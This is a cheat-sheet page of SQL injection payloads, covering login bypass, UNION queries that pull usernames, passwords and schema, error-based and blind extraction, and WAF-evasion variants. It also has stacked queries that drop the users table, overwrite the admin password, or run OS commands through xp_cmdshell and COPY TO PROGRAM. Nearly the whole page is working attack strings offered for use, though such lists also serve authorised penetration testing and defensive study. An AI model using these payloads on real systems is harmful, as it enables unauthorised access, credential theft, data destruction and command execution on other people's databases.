---
title: SQLi
description: >-
  SQL injection payloads for authentication bypass, UNION queries, error-based,
  blind, time-based, stacked-query, and WAF-bypass testing.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# SQLi

## SQL Injection Payloads & Filter Bypass — Cheat Sheet

{% hint style="info" %}
**What is SQL injection?**

SQL injection (SQLi) happens when application input alters a database query. Payload choice depends on query syntax, database engine, number of columns, and whether results, errors, or response delays are visible.
{% endhint %}

Adapt the quote and parentheses to the surrounding query. MySQL line comments need whitespace after `--`, shown here as `-- -`. UNION examples need the correct column count and compatible types; stacked statements depend on driver support. Database functions and privileges differ by engine and version.

<details open>

<summary>Authentication Bypass</summary>

{% code title="Classic OR bypass" overflow="wrap" %}
```text
' OR '1'='1
```
{% endcode %}

{% code title="OR bypass with comment" overflow="wrap" %}
```text
' OR '1'='1'--
```
{% endcode %}

{% code title="OR bypass with block comment" overflow="wrap" %}
```text
' OR '1'='1'/*
```
{% endcode %}

{% code title="Comment out password check" overflow="wrap" %}
```text
admin'--
```
{% endcode %}

{% code title="Numeric OR bypass" overflow="wrap" %}
```text
' OR 1=1--
```
{% endcode %}

{% code title="MySQL hash comment bypass" overflow="wrap" %}
```text
' OR 1=1#
```
{% endcode %}

{% code title="Parenthesized OR bypass" overflow="wrap" %}
```text
') OR ('1'='1
```
{% endcode %}

{% code title="Parenthesized with comment" overflow="wrap" %}
```text
') OR ('1'='1'--
```
{% endcode %}

{% code title="UNION login bypass" overflow="wrap" %}
```text
' UNION SELECT 1,'admin','password'--
```
{% endcode %}

{% code title="Empty string comparison" overflow="wrap" %}
```text
' OR ''='
```
{% endcode %}

</details>

<details open>

<summary>UNION-Based</summary>

{% code title="Generic" overflow="wrap" %}
```text
' UNION SELECT NULL--
```
{% endcode %}

{% code title="Generic" overflow="wrap" %}
```text
' UNION SELECT NULL,NULL--
```
{% endcode %}

{% code title="Generic" overflow="wrap" %}
```text
' UNION SELECT NULL,NULL,NULL--
```
{% endcode %}

{% code title="Generic" overflow="wrap" %}
```text
' ORDER BY 1--
```
{% endcode %}

{% code title="Generic" overflow="wrap" %}
```text
' UNION SELECT username,password FROM users--
```
{% endcode %}

{% code title="MySQL/PostgreSQL" overflow="wrap" %}
```text
' UNION SELECT table_name,NULL FROM information_schema.tables--
```
{% endcode %}

{% code title="MySQL/PostgreSQL" overflow="wrap" %}
```text
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--
```
{% endcode %}

{% code title="MySQL" overflow="wrap" %}
```text
' UNION SELECT @@version,NULL--
```
{% endcode %}

{% code title="PostgreSQL" overflow="wrap" %}
```text
' UNION SELECT version(),NULL--
```
{% endcode %}

{% code title="MSSQL" overflow="wrap" %}
```text
' UNION SELECT @@servername,NULL--
```
{% endcode %}

</details>

<details open>

<summary>Error-Based</summary>

{% code title="MySQL" overflow="wrap" %}
```text
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))--
```
{% endcode %}

{% code title="MySQL" overflow="wrap" %}
```text
' AND UPDATEXML(1,CONCAT(0x7e,(SELECT version()),0x7e),1)--
```
{% endcode %}

{% code title="MySQL" overflow="wrap" %}
```text
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--
```
{% endcode %}

{% code title="MSSQL" overflow="wrap" %}
```text
' AND 1=CONVERT(int,(SELECT @@version))--
```
{% endcode %}

{% code title="PostgreSQL" overflow="wrap" %}
```text
' AND 1=CAST((SELECT version()) AS int)--
```
{% endcode %}

{% code title="Oracle" overflow="wrap" %}
```text
' || (SELECT '' FROM dual) || '
```
{% endcode %}

</details>

<details open>

<summary>Blind (Boolean-Based)</summary>

{% code title="True condition test" overflow="wrap" %}
```text
' AND 1=1--
```
{% endcode %}

{% code title="False condition test" overflow="wrap" %}
```text
' AND 1=2--
```
{% endcode %}

{% code title="MySQL" overflow="wrap" %}
```text
' AND SUBSTRING(@@version,1,1)='5'--
```
{% endcode %}

{% code title="Table existence check" overflow="wrap" %}
```text
' AND (SELECT COUNT(*) FROM users)>0--
```
{% endcode %}

{% code title="Binary search on character" overflow="wrap" %}
```text
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64--
```
{% endcode %}

{% code title="MySQL" overflow="wrap" %}
```text
' AND LENGTH((SELECT database()))>5--
```
{% endcode %}

{% code title="Conditional error" overflow="wrap" %}
```text
' AND (SELECT CASE WHEN (1=1) THEN 1 ELSE (SELECT 1 UNION SELECT 2) END)--
```
{% endcode %}

</details>

<details open>

<summary>Blind (Time-Based)</summary>

{% code title="MySQL" overflow="wrap" %}
```text
' AND SLEEP(5)--
```
{% endcode %}

{% code title="MSSQL" overflow="wrap" %}
```text
'; WAITFOR DELAY '0:0:5'--
```
{% endcode %}

{% code title="PostgreSQL" overflow="wrap" %}
```text
' AND pg_sleep(5)--
```
{% endcode %}

{% code title="MySQL" overflow="wrap" %}
```text
' AND IF(1=1,SLEEP(5),0)--
```
{% endcode %}

{% code title="MSSQL" overflow="wrap" %}
```text
'; IF (1=1) WAITFOR DELAY '0:0:5'--
```
{% endcode %}

{% code title="PostgreSQL" overflow="wrap" %}
```text
' AND (CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)--
```
{% endcode %}

{% code title="MySQL" overflow="wrap" %}
```text
' OR BENCHMARK(10000000,SHA1('test'))--
```
{% endcode %}

</details>

<details open>

<summary>Stacked Queries</summary>

{% code title="Drop table (destructive)" overflow="wrap" %}
```text
'; DROP TABLE users--
```
{% endcode %}

{% code title="Insert new record" overflow="wrap" %}
```text
'; INSERT INTO users VALUES('hacker','hacked')--
```
{% endcode %}

{% code title="Modify admin password" overflow="wrap" %}
```text
'; UPDATE users SET password='hacked' WHERE username='admin'--
```
{% endcode %}

{% code title="MSSQL" overflow="wrap" %}
```text
'; EXEC xp_cmdshell('whoami')--
```
{% endcode %}

{% code title="PostgreSQL" overflow="wrap" %}
```text
'; COPY (SELECT '') TO PROGRAM 'id'--
```
{% endcode %}

</details>

<details open>

<summary>WAF Bypass</summary>

{% code title="MySQL inline comment bypass" overflow="wrap" %}
```text
' /*!UNION*/ /*!SELECT*/ 1,2,3--
```
{% endcode %}

{% code title="URL encoded keywords" overflow="wrap" %}
```text
' %55NION %53ELECT 1,2,3--
```
{% endcode %}

{% code title="Alternating case bypass" overflow="wrap" %}
```text
' uNiOn SeLeCt 1,2,3--
```
{% endcode %}

{% code title="Newline bypass" overflow="wrap" %}
```text
' UNION%0ASELECT%0A1,2,3--
```
{% endcode %}

{% code title="MySQL" overflow="wrap" %}
```text
' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3--
```
{% endcode %}

{% code title="Comment as whitespace" overflow="wrap" %}
```text
'/**/UNION/**/SELECT/**/1,2,3--
```
{% endcode %}

{% code title="Oracle" overflow="wrap" %}
```text
' AND 1=(SELECT 1 FROM dual WHERE 1=1)--
```
{% endcode %}

</details>
